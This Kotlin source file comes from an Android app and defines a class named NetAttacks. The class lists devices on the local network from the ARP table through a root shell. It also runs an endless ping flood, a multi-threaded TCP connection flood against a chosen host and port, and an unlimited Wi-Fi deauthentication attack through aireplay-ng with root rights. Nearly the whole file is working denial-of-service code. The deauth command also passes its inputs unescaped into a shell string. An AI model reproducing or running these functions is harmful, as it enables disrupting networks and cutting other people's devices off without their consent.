package com.wilink.net

import android.content.Context
import android.net.wifi.WifiManager
import kotlinx.coroutines.*
import java.net.InetSocketAddress
import java.net.Socket

class NetAttacks(private val ctx: Context) {

    private val wm = ctx.applicationContext
        .getSystemService(Context.WIFI_SERVICE) as WifiManager

    fun devices(root: RootShell): List<Pair<String, String>> =
        (root.exec("cat /proc/net/arp") ?: "").lineSequence().drop(1)
            .mapNotNull { l ->
                val p = l.split(Regex("\\s+"))
                if (p.size >= 6 && p[3] != "00:00:00:00:00:00") p[0] to p[3] else null
            }.toList()

    suspend fun pingFlood(target: String, onOut: (String) -> Unit) = coroutineScope<Unit> {
        val p = ProcessBuilder("ping", "-i", "0.2", target).redirectErrorStream(true).start()
        launch(Dispatchers.IO) { p.inputStream.bufferedReader().forEachLine(onOut) }
        try { awaitCancellation() } finally { p.destroy() }
    }

    suspend fun synFlood(host: String, port: Int, workers: Int = 16, onOut: (String) -> Unit) =
        coroutineScope<Unit> {
            var sent = 0L
            repeat(workers) {
                launch(Dispatchers.IO) {
                    while (isActive) {
                        runCatching {
                            Socket().use { s ->
                                s.connect(InetSocketAddress(host, port), 400)
                                synchronized(this@NetAttacks) { sent++ }
                                onOut("SYN $host:$port total=$sent")
                            }
                        }
                    }
                }
            }
            awaitCancellation()
        }

    suspend fun deauth(bssid: String, iface: String, onOut: (String) -> Unit) = coroutineScope<Unit> {
        val p = ProcessBuilder("su", "-c", "aireplay-ng --deauth 0 -a $bssid $iface")
            .redirectErrorStream(true).start()
        launch(Dispatchers.IO) { p.inputStream.bufferedReader().forEachLine(onOut) }
        try { awaitCancellation() } finally { p.destroy() }
    }

    @Suppress("DEPRECATION")
    fun currentSsid() = wm.connectionInfo.ssid?.trim('"') ?: "-"

    @Suppress("DEPRECATION")
    fun currentIp(): String {
        val ip = wm.connectionInfo.ipAddress
        return if (ip == 0) "-"
        else "${ip and 0xff}.${ip shr 8 and 0xff}.${ip shr 16 and 0xff}.${ip shr 24 and 0xff}"
    }
}